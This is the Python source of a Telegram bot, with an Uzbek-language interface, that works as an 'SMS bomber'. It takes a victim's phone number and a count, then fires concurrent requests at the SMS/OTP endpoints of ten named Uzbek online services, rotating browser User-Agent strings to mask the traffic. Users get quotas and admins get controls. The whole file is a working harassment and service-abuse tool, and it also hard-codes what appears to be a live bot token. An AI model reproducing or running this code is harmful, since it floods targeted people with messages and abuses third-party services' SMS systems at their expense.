import asyncio
import json
import os
import time
import random
import aiohttp
from datetime import datetime
from typing import Dict, Optional
from aiogram import Bot, Dispatcher, F, types
from aiogram.filters import Command
from aiogram.types import (
    ReplyKeyboardMarkup, KeyboardButton, InlineKeyboardMarkup, InlineKeyboardButton,
    Message, CallbackQuery
)
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.context import FSMContext
from aiogram.fsm.storage.memory import MemoryStorage

# ========== KONFIGURATSIYA ==========
BOT_TOKEN = "8698722298:AAFrc3hEXsZCcAEHeuiBIZ0XlojpOllRXh4"
MASTER_ADMIN_ID = 8505118420
DATA_FILE = "users_data.json"
DEFAULT_USER_LIMIT = 100
REQUEST_TIMEOUT = 0.3
MAX_CONCURRENT_REQUESTS = 50
BATCH_SIZE = 25

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/119.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/120.0.0.0",
]

APIS = [
    {"url": "https://api.brandstore.uz/api/auth/code/create/", "data": lambda p: {"phone": p}},
    {"url": "https://oqtepalavash.uz/api/sms/Send", "data": lambda p: {"phone": p}},
    {"url": "https://api.uybor.uz/api/v1/auth/code", "data": lambda p: {"phone": f"+{p}"}},
    {"url": "https://api.rahmat.uz/api/v1/auth/phone", "data": lambda p: {"phone": p}},
    {"url": "https://hovlee.uz/api/v1/auth/login", "data": lambda p: {"phone": f"+{p}"}},
    {"url": "https://api.alifshop.uz/web/client/auth/request-login", "data": lambda p: {"phone": p}},
    {"url": "https://api.dafna.uz/api/send-code", "data": lambda p: {"phone": p}},
    {"url": "https://api.multibank.uz/api/otp-by-phone", "data": lambda p: {"phone": p}},
    {"url": "https://api.openshop.uz/api/v1/auth/login-phone", "data": lambda p: {"phone": p}},
    {"url": "https://api.soff.uz/auth/register/", "data": lambda p: {"phone_or_email": f"+{p}", "role": "customer"}},
]

class AttackState(StatesGroup):
    waiting_phone = State()
    waiting_count = State()

class LimitAddState(StatesGroup):
    waiting_user_id = State()
    waiting_amount = State()

class UserDataManager:
    def __init__(self, filename: str):
        self.filename = filename
        self.data = self._load_data()
    
    def _load_data(self) -> dict:
        if os.path.exists(self.filename):
            try:
                with open(self.filename, 'r', encoding='utf-8') as f:
                    data = json.load(f)
                    if "users" not in data:
                        data["users"] = {}
                    if "admins" not in data:
                        data["admins"] = [MASTER_ADMIN_ID]
                    return data
            except:
                return {"users": {}, "admins": [MASTER_ADMIN_ID]}
        return {"users": {}, "admins": [MASTER_ADMIN_ID]}
    
    def _save_data(self):
        with open(self.filename, 'w', encoding='utf-8') as f:
            json.dump(self.data, f, indent=2, ensure_ascii=False)
    
    def is_master_admin(self, user_id: int) -> bool:
        return user_id == MASTER_ADMIN_ID
    
    def is_admin(self, user_id: int) -> bool:
        return user_id == MASTER_ADMIN_ID or str(user_id) in self.data.get("admins", [])
    
    def register_user(self, user_id: int, username: str = None):
        user_id_str = str(user_id)
        if "users" not in self.data:
            self.data["users"] = {}
        if user_id_str not in self.data["users"]:
            self.data["users"][user_id_str] = {
                "limit": DEFAULT_USER_LIMIT,
                "used": 0,
                "username": username,
                "first_seen": datetime.now().isoformat()
            }
            self._save_data()
            return True
        return False
    
    def get_user_limit(self, user_id: int) -> int:
        user_id_str = str(user_id)
        if "users" not in self.data:
            self.data["users"] = {}
        if user_id_str not in self.data["users"]:
            self.register_user(user_id)
        return self.data["users"][user_id_str].get("limit", DEFAULT_USER_LIMIT)
    
    def get_used_count(self, user_id: int) -> int:
        user_id_str = str(user_id)
        if "users" not in self.data:
            self.data["users"] = {}
        if user_id_str not in self.data["users"]:
            self.register_user(user_id)
        return self.data["users"][user_id_str].get("used", 0)
    
    def get_remaining_limit(self, user_id: int) -> int:
        return self.get_user_limit(user_id) - self.get_used_count(user_id)
    
    def use_limit(self, user_id: int, amount: int) -> bool:
        user_id_str = str(user_id)
        current_limit = self.get_user_limit(user_id)
        used = self.get_used_count(user_id)
        if used + amount > current_limit:
            return False
        self.data["users"][user_id_str]["used"] = used + amount
        self._save_data()
        return True
    
    def add_limit(self, user_id: int, amount: int) -> int:
        user_id_str = str(user_id)
        if "users" not in self.data:
            self.data["users"] = {}
        if user_id_str not in self.data["users"]:
            self.register_user(user_id)
        self.data["users"][user_id_str]["limit"] = self.data["users"][user_id_str].get("limit", DEFAULT_USER_LIMIT) + amount
        self._save_data()
        return self.data["users"][user_id_str]["limit"]
    
    def get_all_users(self) -> dict:
        return self.data.get("users", {})
    
    def clear_all_users(self):
        self.data["users"] = {}
        self.data["admins"] = [MASTER_ADMIN_ID]
        self._save_data()

class UltraFastAttackManager:
    def __init__(self):
        self.active_tasks: Dict[str, Dict] = {}
        self.stop_flags: Dict[str, bool] = {}
        self.global_stop = False
        self.session: Optional[aiohttp.ClientSession] = None
        self.semaphore = asyncio.Semaphore(MAX_CONCURRENT_REQUESTS)
    
    async def init_session(self):
        connector = aiohttp.TCPConnector(
            limit=MAX_CONCURRENT_REQUESTS,
            limit_per_host=MAX_CONCURRENT_REQUESTS,
            ttl_dns_cache=600
        )
        self.session = aiohttp.ClientSession(
            headers={"User-Agent": random.choice(USER_AGENTS)},
            timeout=aiohttp.ClientTimeout(total=REQUEST_TIMEOUT),
            connector=connector
        )
    
    async def close_session(self):
        if self.session:
            await self.session.close()
    
    async def send_request(self, api: dict, phone: str) -> bool:
        if self.global_stop:
            return False
        async with self.semaphore:
            try:
                clean_phone = phone.replace('+', '').strip()
                data = api["data"](clean_phone)
                headers = {"User-Agent": random.choice(USER_AGENTS)}
                async with self.session.post(api["url"], json=data, headers=headers) as resp:
                    return resp.status in [200, 201, 202, 204, 400, 401, 403]
            except:
                return False
    
    async def hyper_attack(self, phone: str, target_count: int, admin_chat_id: int, 
                           message_id: int, bot: Bot, task_id: str, user_id: int):
        self.stop_flags[task_id] = False
        sent = 0
        api_index = 0
        total_apis = len(APIS)
        start_time = time.time()
        
        await bot.edit_message_text(
            f"BOMBER ISHGA TUSHDI!\n\nRaqam: {phone}\nMaqsad: {target_count} ta SMS\nYuborilgan: 0/{target_count} (0%)",
            chat_id=admin_chat_id,
            message_id=message_id,
            reply_markup=InlineKeyboardMarkup(
                inline_keyboard=[[
                    InlineKeyboardButton(text="HUJUMNI TO'XTATISH", callback_data=f"stop_attack:{task_id}")
                ]]
            )
        )
        
        last_update = 0
        update_interval = min(100, target_count // 10) if target_count > 100 else 50
        
        while sent < target_count and not self.stop_flags.get(task_id, False) and not self.global_stop:
            batch_apis = []
            batch_count = min(BATCH_SIZE, target_count - sent)
            for _ in range(batch_count):
                api = APIS[api_index % total_apis]
                batch_apis.append(api)
                api_index += 1
                sent += 1
            
            tasks = [self.send_request(api, phone) for api in batch_apis]
            await asyncio.gather(*tasks, return_exceptions=True)
            
            if sent - last_update >= update_interval or sent >= target_count:
                last_update = sent
                percent = int((sent / target_count) * 100) if target_count > 0 else 0
                elapsed = time.time() - start_time
                speed = int(sent / elapsed) if elapsed > 0 else 0
                
                try:
                    await bot.edit_message_text(
                        f"BOMBER ISHLAMOQDA!\n\nRaqam: {phone}\nYuborilgan: {sent}/{target_count} ({percent}%)\nTezlik: {speed} ta/sekund\nDavom etdi: {int(elapsed)} sekund",
                        chat_id=admin_chat_id,
                        message_id=message_id,
                        reply_markup=InlineKeyboardMarkup(
                            inline_keyboard=[[
                                InlineKeyboardButton(text="HUJUMNI TO'XTATISH", callback_data=f"stop_attack:{task_id}")
                            ]]
                        )
                    )
                except:
                    pass
        
        elapsed = time.time() - start_time
        final_speed = int(sent / elapsed) if elapsed > 0 else 0
        
        if self.stop_flags.get(task_id, False):
            status = "SIZ TOMONIDAN TO'XTATILDI"
        elif self.global_stop:
            status = "ADMIN TOMONIDAN TO'XTATILDI"
        else:
            status = "TUGALLANDI"
        
        await bot.edit_message_text(
            f"{status}\n\nRaqam: {phone}\nYuborilgan: {sent}/{target_count}\nTezlik: {final_speed} ta/sekund\nVaqt: {elapsed:.1f} sekund",
            chat_id=admin_chat_id,
            message_id=message_id
        )
        
        self.stop_flags.pop(task_id, None)
        if task_id in self.active_tasks:
            del self.active_tasks[task_id]
    
    def start_attack(self, phone: str, count: int, admin_chat_id: int, 
                     message_id: int, bot: Bot, user_id: int) -> str:
        task_id = f"{phone}_{int(time.time() * 1000)}"
        task = asyncio.create_task(
            self.hyper_attack(phone, count, admin_chat_id, message_id, bot, task_id, user_id)
        )
        self.active_tasks[task_id] = {"task": task, "phone": phone, "user_id": user_id}
        return task_id
    
    def stop_attack(self, task_id: str):
        if task_id in self.stop_flags:
            self.stop_flags[task_id] = True
    
    def stop_all_attacks(self):
        self.global_stop = True
        for task_id in self.stop_flags:
            self.stop_flags[task_id] = True
        asyncio.create_task(self._reset_global_stop())
    
    async def _reset_global_stop(self):
        await asyncio.sleep(0.5)
        self.global_stop = False
    
    def get_active_count(self) -> int:
        return len(self.active_tasks)

# ========== BOT INITIALIZATION ==========
storage = MemoryStorage()
bot = Bot(token=BOT_TOKEN)
dp = Dispatcher(storage=storage)
data_manager = UserDataManager(DATA_FILE)
attack_manager = UltraFastAttackManager()

# ========== KEYBOARDS ==========
def get_user_keyboard() -> ReplyKeyboardMarkup:
    buttons = [
        [KeyboardButton(text="BOMBER BOSHLASH")],
        [KeyboardButton(text="Mening limitim")]
    ]
    return ReplyKeyboardMarkup(keyboard=buttons, resize_keyboard=True)

def get_admin_keyboard() -> ReplyKeyboardMarkup:
    buttons = [
        [KeyboardButton(text="BOMBER BOSHLASH")],
        [KeyboardButton(text="Mening limitim"), KeyboardButton(text="LIMITLAR")],
        [KeyboardButton(text="HAMMA SO'ROVLARNI BEKOR QILISH")]
    ]
    return ReplyKeyboardMarkup(keyboard=buttons, resize_keyboard=True)

def get_master_keyboard() -> ReplyKeyboardMarkup:
    buttons = [
        [KeyboardButton(text="BOMBER BOSHLASH")],
        [KeyboardButton(text="Mening limitim"), KeyboardButton(text="LIMITLAR")],
        [KeyboardButton(text="HAMMA SO'ROVLARNI BEKOR QILISH")],
        [KeyboardButton(text="LIMIT QO'SHISH"), KeyboardButton(text="FOYDALANUVCHILAR")],
        [KeyboardButton(text="TOZALASH")]
    ]
    return ReplyKeyboardMarkup(keyboard=buttons, resize_keyboard=True)

# ========== HANDLERS ==========
@dp.message(Command("start"))
async def start_command(message: Message):
    user_id = message.from_user.id
    username = message.from_user.username
    
    # Foydalanuvchini ro'yxatdan o'tkazish
    data_manager.register_user(user_id, username)
    
    is_master = data_manager.is_master_admin(user_id)
    is_admin = data_manager.is_admin(user_id)
    remaining = data_manager.get_remaining_limit(user_id)
    limit = data_manager.get_user_limit(user_id)
    used = data_manager.get_used_count(user_id)
    
    welcome_text = f"Xush kelibsiz!\n\nSizning limitingiz: {remaining}/{limit}\nIshlatilgan: {used} ta SMS\n\nBOMBER BOSHLASH tugmasini bosing!"
    
    if is_master:
        await message.answer(f"MASTER ADMIN PANELI\n\n{welcome_text}", reply_markup=get_master_keyboard())
    elif is_admin:
        await message.answer(f"ADMIN PANELI\n\n{welcome_text}", reply_markup=get_admin_keyboard())
    else:
        await message.answer(welcome_text, reply_markup=get_user_keyboard())

@dp.message(F.text == "BOMBER BOSHLASH")
async def start_bomber(message: Message, state: FSMContext):
    user_id = message.from_user.id
    remaining = data_manager.get_remaining_limit(user_id)
    
    if remaining <= 0:
        await message.answer(f"LIMIT TUGAGAN! Qolgan limit: {remaining}")
        return
    
    await state.set_state(AttackState.waiting_phone)
    await message.answer(f"Qolgan limit: {remaining} ta\n\nTelefon raqamni yuboring:\nMisol: 998901234567")

@dp.message(AttackState.waiting_phone)
async def get_phone(message: Message, state: FSMContext):
    phone = message.text.strip().replace('+', '').replace(' ', '').replace('-', '')
    if not phone.isdigit() or len(phone) < 9:
        await message.answer("Notogri raqam! Misol: 998901234567")
        return
    await state.update_data(phone=phone)
    await state.set_state(AttackState.waiting_count)
    user_id = message.from_user.id
    remaining = data_manager.get_remaining_limit(user_id)
    await message.answer(f"Raqam: {phone}\n\nNechta SMS yuborilsin?\nQolgan limit: {remaining}")

@dp.message(AttackState.waiting_count)
async def get_count(message: Message, state: FSMContext):
    user_id = message.from_user.id
    remaining = data_manager.get_remaining_limit(user_id)
    
    try:
        count = int(message.text.strip())
        if count <= 0 or count > remaining:
            await message.answer(f"Limit yetarli emas! Qolgan limit: {remaining}")
            return
    except:
        await message.answer("Son kiriting!")
        return
    
    data_manager.use_limit(user_id, count)
    data = await state.get_data()
    phone = data.get('phone')
    
    progress_msg = await message.answer(f"Tayyorlanmoqda...\nRaqam: {phone}\nMaqsad: {count} ta SMS")
    attack_manager.start_attack(phone, count, message.chat.id, progress_msg.message_id, bot, user_id)
    await state.clear()
    await message.answer(f"Bomber ishga tushdi!\nRaqam: {phone}\nMaqsad: {count} ta")

@dp.message(F.text == "Mening limitim")
async def my_limit(message: Message):
    user_id = message.from_user.id
    limit = data_manager.get_user_limit(user_id)
    used = data_manager.get_used_count(user_id)
    remaining = limit - used
    await message.answer(f"SIZNING LIMITINGIZ\n\nUmumiy: {limit}\nQolgan: {remaining}\nIshlatilgan: {used}")

@dp.message(F.text == "LIMITLAR")
async def show_limits(message: Message):
    user_id = message.from_user.id
    if not data_manager.is_admin(user_id):
        await message.answer("Ruxsat yoq!")
        return
    
    users = data_manager.get_all_users()
    if not users:
        await message.answer("Hech qanday foydalanuvchi topilmadi!")
        return
    
    text = "FOYDALANUVCHILAR LIMITLARI\n\n"
    for uid, info in users.items():
        remaining = info.get("limit", 0) - info.get("used", 0)
        text += f"ID: {uid} -> Qolgan: {remaining}/{info.get('limit', 0)}\n"
    await message.answer(text)

@dp.message(F.text == "HAMMA SO'ROVLARNI BEKOR QILISH")
async def stop_all_attacks(message: Message):
    user_id = message.from_user.id
    if not data_manager.is_admin(user_id):
        await message.answer("Ruxsat yoq!")
        return
    
    active_count = attack_manager.get_active_count()
    attack_manager.stop_all_attacks()
    await message.answer(f"{active_count} ta hujum ADMIN tomonidan to'xtatildi!")

@dp.message(F.text == "LIMIT QO'SHISH")
async def add_limit_start(message: Message, state: FSMContext):
    user_id = message.from_user.id
    if not data_manager.is_master_admin(user_id):
        await message.answer("Bu komanda faqat Master Admin uchun!")
        return
    
    await state.set_state(LimitAddState.waiting_user_id)
    await message.answer("LIMIT QO'SHISH\n\nFoydalanuvchi ID sini yuboring:")

@dp.message(LimitAddState.waiting_user_id)
async def get_limit_user_id(message: Message, state: FSMContext):
    try:
        user_id = int(message.text.strip())
        await state.update_data(target_user_id=user_id)
        await state.set_state(LimitAddState.waiting_amount)
        current_limit = data_manager.get_user_limit(user_id)
        await message.answer(f"Foydalanuvchi ID: {user_id}\nHozirgi limit: {current_limit}\n\nQancha limit qoshilsin?")
    except:
        await message.answer("Notogri ID!")

@dp.message(LimitAddState.waiting_amount)
async def get_limit_amount(message: Message, state: FSMContext):
    try:
        amount = int(message.text.strip())
        if amount <= 0 or amount > 10000:
            await message.answer("1-10000 oraligida son kiriting!")
            return
        
        data = await state.get_data()
        target_user_id = data.get('target_user_id')
        new_limit = data_manager.add_limit(target_user_id, amount)
        await message.answer(f"Limit qoshildi!\nFoydalanuvchi: {target_user_id}\nYangi limit: {new_limit}")
        await state.clear()
    except:
        await message.answer("Notogri son!")

@dp.message(F.text == "FOYDALANUVCHILAR")
async def show_all_users(message: Message):
    user_id = message.from_user.id
    if not data_manager.is_master_admin(user_id):
        await message.answer("Bu komanda faqat Master Admin uchun!")
        return
    
    users = data_manager.get_all_users()
    if not users:
        await message.answer("Hech qanday foydalanuvchi topilmadi!")
        return
    
    text = "BARCHA FOYDALANUVCHILAR\n\n"
    for uid, info in users.items():
        remaining = info.get("limit", 0) - info.get("used", 0)
        username = info.get("username", "No username")
        text += f"ID: {uid} (@{username}) | Qolgan: {remaining}/{info.get('limit', 0)}\n"
    await message.answer(text)

@dp.message(F.text == "TOZALASH")
async def clear_data(message: Message):
    user_id = message.from_user.id
    if not data_manager.is_master_admin(user_id):
        await message.answer("Bu komanda faqat Master Admin uchun!")
        return
    
    data_manager.clear_all_users()
    await message.answer("BARCHA MALUMOTLAR TOZALANDI!")

@dp.callback_query(lambda c: c.data and c.data.startswith("stop_attack:"))
async def stop_attack_callback(callback: CallbackQuery):
    task_id = callback.data.split(":")[1]
    attack_manager.stop_attack(task_id)
    await callback.answer("Hujum to'xtatildi!")
    await callback.message.edit_text("HUJUM TO'XTATILDI!")

# ========== MAIN ==========
async def main():
    print("=" * 50)
    print("SMS BOMBER BOT")
    print("=" * 50)
    await attack_manager.init_session()
    print("Bot ishga tushdi!")
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())